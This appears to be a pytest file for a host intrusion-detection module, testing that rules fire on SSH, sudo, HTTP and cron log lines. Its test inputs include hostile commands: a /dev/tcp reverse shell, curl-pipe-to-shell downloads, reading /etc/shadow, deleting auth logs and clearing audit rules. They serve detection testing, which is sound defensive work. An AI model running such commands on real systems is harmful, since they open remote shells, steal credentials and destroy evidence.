"""Detection content: decoders, rules and IoC matching."""
from alderson_fleet.config import Settings
from alderson_fleet.manager import detection

ST = Settings()


def _hit(raw: str, *, source: str = "journald:sshd", category: str = "auth", entity: str = "") -> list[dict]:
    return detection.detect_event(ST, "vm-office-01-abc", {
        "raw": raw, "source": source, "category": category, "entity_id": entity,
        "ts": None, "surface": "host_ebpf",
    })


def test_content_loads():
    stats = detection.content_stats(ST)
    assert stats["decoders"] >= 12
    assert stats["rules"] >= 20


def test_sshd_root_login_fires():
    hits = _hit("sshd[42]: Accepted publickey for root from 198.51.100.7 port 51022 ssh2")
    ids = {h["template_key"] for h in hits}
    assert "rule:sshd_root_login" in ids
    hit = next(h for h in hits if h["template_key"] == "rule:sshd_root_login")
    assert hit["severity"] == "HIGH"
    assert hit["entity_id"] == "198.51.100.7"
    assert "198.51.100.7" in hit["title"]
    assert "T1078" in hit["description"]


def test_sshd_password_root_is_critical():
    hits = _hit("sshd[7]: Accepted password for root from 203.0.113.9 port 40000 ssh2")
    severities = {h["template_key"]: h["severity"] for h in hits}
    assert severities.get("rule:sshd_root_login_password") == "CRITICAL"


def test_journald_ssh_service_source_decodes_without_pid_prefix():
    # Ubuntu journald stores only the message text (no "sshd[pid]:" prefix) under ssh.service
    hits = _hit("Invalid user baduser from 127.0.0.1 port 46494", source="journald:ssh.service")
    assert [h["template_key"] for h in hits] == ["rule:sshd_invalid_user"]
    assert hits[0]["entity_id"] == "127.0.0.1" and hits[0]["severity"] == "MEDIUM"


def test_normal_failed_login_is_quiet():
    assert _hit("sshd[9]: Failed password for deploy from 203.0.113.4 port 2222 ssh2") == []


def test_invalid_user_fires_medium():
    hits = _hit("sshd[9]: Invalid user oracle from 203.0.113.4 port 2222")
    assert [h["template_key"] for h in hits] == ["rule:sshd_invalid_user"]
    assert hits[0]["severity"] == "MEDIUM"


def test_sudo_root_shell_and_account_change():
    shell = _hit(
        "sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/bash",
        source="journald:sudo", category="auth",
    )
    assert "rule:sudo_root_shell" in {h["template_key"] for h in shell}
    acct = _hit(
        "sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/sbin/useradd -m bob",
        source="journald:sudo", category="auth",
    )
    assert "rule:sudo_account_change" in {h["template_key"] for h in acct}
    fw = _hit(
        "sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/sbin/iptables -F",
        source="journald:sudo", category="auth",
    )
    assert "rule:sudo_rule_change" in {h["template_key"] for h in fw}


def test_usermod_privileged_group():
    hits = _hit("usermod[12]: add 'bob' to group 'sudo'", source="journald:usermod", category="audit")
    hit = next(h for h in hits if h["template_key"] == "rule:user_added_to_privileged_group")
    assert hit["severity"] == "HIGH"
    assert hit["entity_id"] == "bob"
    quiet = _hit("usermod[12]: add 'bob' to group 'developers'", source="journald:usermod", category="audit")
    assert "rule:user_added_to_privileged_group" not in {h["template_key"] for h in quiet}


def test_reverse_shell_and_curl_pipe():
    rs = _hit("bash -i >& /dev/tcp/198.51.100.5/4444 0>&1", source="journald:audit", category="audit")
    assert "rule:reverse_shell" in {h["template_key"] for h in rs}
    dl = _hit("curl -fsSL http://198.51.100.5/install.sh | bash", source="journald:audit", category="audit")
    assert "rule:download_and_execute" in {h["template_key"] for h in dl}


def test_file_and_log_tampering():
    shadow = _hit("cat /etc/shadow", source="journald:audit", category="audit")
    assert "rule:shadow_file_read" in {h["template_key"] for h in shadow}
    logs = _hit("rm -rf /var/log/auth.log", source="journald:audit", category="audit")
    assert "rule:log_tamper" in {h["template_key"] for h in logs}
    audit = _hit("auditctl -D", source="journald:audit", category="audit")
    assert "rule:audit_tamper" in {h["template_key"] for h in audit}
    suid = _hit("chmod u+s /tmp/rootme", source="journald:audit", category="audit")
    assert "rule:setuid_bit_set" in {h["template_key"] for h in suid}


def test_http_sensitive_path():
    raw = '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET /.env HTTP/1.1" 404 153 "-" "curl/8"'
    hits = _hit(raw, source="nginx:access", category="http")
    assert "rule:http_sensitive_path" in {h["template_key"] for h in hits}
    ok = _hit('203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET /index.html HTTP/1.1" 200 1024', source="nginx:access", category="http")
    assert "rule:http_sensitive_path" not in {h["template_key"] for h in ok}


def test_cron_download_rule():
    hits = _hit("(root) CMD (curl -s http://198.51.100.5/x.sh | sh)", source="journald:CRON", category="audit")
    assert "rule:cron_download" in {h["template_key"] for h in hits}


def test_ioc_ip_match(tmp_path):
    ioc = tmp_path / "iocs.yaml"
    ioc.write_text("ips:\n  - 198.51.100.77\n", encoding="utf-8")
    st = Settings(ioc_file=str(ioc))
    hits = detection.detect_event(st, "vm-office-01-abc", {
        "raw": "sshd[3]: Failed password for deploy from 198.51.100.77 port 2222 ssh2",
        "source": "journald:sshd", "category": "auth", "entity_id": "", "ts": None,
    })
    ioc_hits = [h for h in hits if h["category"] == "ioc"]
    assert len(ioc_hits) == 1
    assert ioc_hits[0]["severity"] == "HIGH"
    assert "198.51.100.77" in ioc_hits[0]["title"]
    assert ioc_hits[0]["entity_id"] == "198.51.100.77"


def test_detection_never_raises_on_garbage():
    assert _hit("") == []
    assert _hit("\x00\x01 binary junk " * 50) == []
